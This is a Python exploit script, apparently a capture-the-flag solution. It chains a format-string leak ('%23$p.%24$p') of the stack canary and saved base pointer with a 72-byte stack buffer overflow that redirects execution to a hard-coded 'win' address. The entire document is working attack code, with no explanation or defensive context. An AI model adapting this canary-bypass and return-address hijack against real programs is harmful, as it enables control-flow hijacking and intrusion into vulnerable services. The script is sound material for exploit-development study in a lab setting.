import sys, os, struct
WIN = 0x4012a4
# win+5 skips endbr64;push rbp to fix stack alignment
def run(recv, send):
    def until(tok):
        b = b""
        while tok not in b:
            c = recv(1)
            if not c: break
            b += c
        return b
    until(b"name?\n")
    send(b"%23$p.%24$p")
    until(b"Hello!\n")
    line = until(b"\n").strip()
    canary, rbp = [int(x, 16) for x in line.split(b".")]
    until(b"something:\n")
    pl = b"A" * 72 + struct.pack("<QQQ", canary, rbp, WIN + 5)
    send(pl)
    out = b""
    while True:
        c = recv(4096)
        if not c: break
        out += c
    return out
if __name__ == "__main__":
    def recv(n):
        return os.read(0, n)
    def send(b):
        os.write(1, b)
    out = run(recv, send)
    sys.stderr.write(out.decode(errors="replace"))
